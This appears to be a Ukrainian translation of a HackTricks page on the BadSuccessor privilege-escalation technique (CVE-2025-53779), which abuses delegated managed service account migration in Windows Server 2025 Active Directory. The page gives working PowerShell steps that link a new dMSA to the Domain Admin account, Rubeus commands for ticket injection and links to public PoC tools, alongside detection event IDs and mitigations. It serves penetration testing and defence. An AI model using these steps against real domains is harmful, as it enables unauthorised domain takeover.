# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: підвищення привілеїв через зловживання делегованою міграцією MSA

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Огляд

Делеговані керовані службові облікові записи (**dMSA**) — це наступне покоління **gMSA** , що з’явилося у Windows Server 2025.  Легітимний процес міграції дає змогу адміністраторам замінити *старий* обліковий запис (користувача, комп’ютера або служби) на dMSA, прозоро зберігши дозволи.  Цей процес доступний через командлети PowerShell, як-от `Start-ADServiceAccountMigration` і `Complete-ADServiceAccountMigration`, і спирається на два атрибути LDAP об’єкта **dMSA**:

* **`msDS-ManagedAccountPrecededByLink`** — *посилання DN* на замінений (старий) обліковий запис.
* **`msDS-DelegatedMSAState`**       — стан міграції (`0` = немає, `1` = виконується, `2` = *завершено*).<sup>[[1]](#references)</sup>

Якщо зловмисник може створити **будь-який** dMSA в OU і безпосередньо змінити ці 2 атрибути, LSASS і KDC сприйматимуть dMSA як *наступника* пов’язаного облікового запису.  Коли зловмисник згодом автентифікується як dMSA, **він отримує всі привілеї пов’язаного облікового запису** — аж до рівня **адміністратора домену** , якщо пов’язано обліковий запис адміністратора.<sup>[[1]](#references)</sup>

У 2025 році Unit 42 назвала цей метод **BadSuccessor** . Згодом Microsoft присвоїла йому ідентифікатор **CVE-2025-53779** і випустила оновлення безпеки в **серпні 2025 року**. Цей метод і далі актуальний для середовищ Windows Server 2025 без встановлених виправлень, а також під час перевірки небезпечного делегування в OU.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Навіть на виправлених контролерах домену [двостороння міграція dMSA](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) може наражати цільовий обліковий запис на ризик, якщо зловмисник також може змінювати його атрибути міграції. Це вужчий сценарій, ніж початкова атака на довільний цільовий обліковий запис.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Передумови атаки

1. Обліковий запис, якому *дозволено* створювати об’єкти в **організаційному підрозділі (OU)** *і* який має принаймні один із таких дозволів:
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** клас об’єктів
   * `Create Child` → **`All Objects`** (загальний дозвіл на створення)
2. Мережеве підключення до LDAP і Kerberos (стандартний сценарій із приєднаним до домену комп’ютером / віддалена атака).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Виявлення вразливих OU

Unit 42 випустила допоміжний скрипт PowerShell, який аналізує дескриптори безпеки кожного OU та позначає потрібні ACE:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Усередині скрипт виконує сторінковий LDAP-пошук за умовою `(objectClass=organizationalUnit)` і перевіряє кожен атрибут `nTSecurityDescriptor` на наявність

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (клас об’єктів *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Етапи експлуатації

Щойно виявлено OU, доступний для запису, до атаки залишаються лише 3 LDAP-записи:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Після реплікації зловмисник може просто **увійти** як `attacker_dMSA$` або запросити квиток Kerberos TGT — Windows сформує токен *заміненого* облікового запису.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Автоматизація

Кілька загальнодоступних PoC автоматизують увесь робочий процес, зокрема отримання пароля та керування квитками:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* Модуль NetExec – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Після експлуатації

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Виявлення та пошук загроз

Увімкніть **аудит об’єктів** для OU та відстежуйте такі події безпеки Windows:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – створення об’єкта **dMSA**
* **5136** – змінення **`msDS-ManagedAccountPrecededByLink`**
* **4662** – зміни певних атрибутів
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – видача TGT для dMSA

Кореляція подій `4662` (зміна атрибута), `4741` (створення облікового запису комп’ютера/служби) та `4624` (подальший вхід) дає змогу швидко виявити активність BadSuccessor. Рішення XDR, як-от **XSIAM** , постачаються з готовими до використання запитами (див. посилання).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Захист

* Установіть оновлення безпеки Microsoft для **CVE-2025-53779** і перевірте рівень оновлення кожного контролера домену Windows Server 2025.<sup>[[6]](#references)</sup>
* Дотримуйтеся принципу **найменших привілеїв** — делегуйте керування *службовими обліковими записами* лише довіреним ролям.
* Видаліть дозволи `Create Child` / `msDS-DelegatedManagedServiceAccount` з тих OU, де вони не потрібні.
* Відстежуйте наведені вище ідентифікатори подій і налаштуйте сповіщення, якщо облікові записи *не рівня Tier 0* створюють або редагують dMSA.

## <span class="translation-source-anchor" id="see-also"></span>Див. також


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [BadSuccessor: зловживання dMSA для підвищення привілеїв в Active Directory – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Коли хороші облікові записи стають поганими: експлуатація делегованих керованих облікових записів служби](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [PoC SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – колекція інструментів для пентесту](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [Модуль BadSuccessor для NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Центр реагування на загрози безпеці Microsoft – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
